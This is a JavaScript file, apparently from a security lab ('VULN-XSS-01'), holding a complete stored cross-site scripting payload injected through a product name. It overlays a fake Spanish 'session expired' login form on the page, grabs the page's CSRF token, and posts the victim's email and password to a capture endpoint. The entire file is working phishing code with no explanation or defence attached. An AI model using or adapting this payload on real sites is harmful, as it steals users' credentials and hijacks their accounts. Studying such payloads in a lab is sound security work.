// VULN-XSS-01 (laboratorio): script cargado desde el nombre de un producto.
// Muestra un formulario falso de "sesion expirada" y envia lo escrito a /__lab/captura.
(function () {
  var token = (document.querySelector('input[name="csrf"]') || {}).value || '';
  var box = document.createElement('div');
  box.id = 'lab-sesion';
  box.style.cssText = 'position:fixed;inset:0;background:rgba(0,0,0,.6);display:flex;align-items:center;justify-content:center;z-index:99999';
  box.innerHTML = '<form id="lab-f" style="background:#fff;padding:24px;border-radius:12px;width:320px;font-family:sans-serif;color:#111">' +
    '<h2 style="margin:0 0 8px;font-size:20px">Tu sesión expiró</h2>' +
    '<p style="margin:0 0 12px;font-size:14px">Vuelve a ingresar tu contraseña para continuar.</p>' +
    '<label style="font-size:13px">Correo</label><input name="email" type="email" required style="width:100%;margin:4px 0 12px;padding:8px;box-sizing:border-box">' +
    '<label style="font-size:13px">Contraseña</label><input name="password" type="password" required style="width:100%;margin:4px 0 12px;padding:8px;box-sizing:border-box">' +
    '<button style="width:100%;padding:10px;background:#1f2937;color:#fff;border:0;border-radius:8px">Ingresar</button></form>';
  document.body.appendChild(box);
  document.getElementById('lab-f').addEventListener('submit', function (event) {
    event.preventDefault();
    var data = new FormData(this);
    data.append('csrf', token);
    fetch('/__lab/captura', { method: 'POST', body: data, credentials: 'same-origin' });
    box.remove();
  });
})();
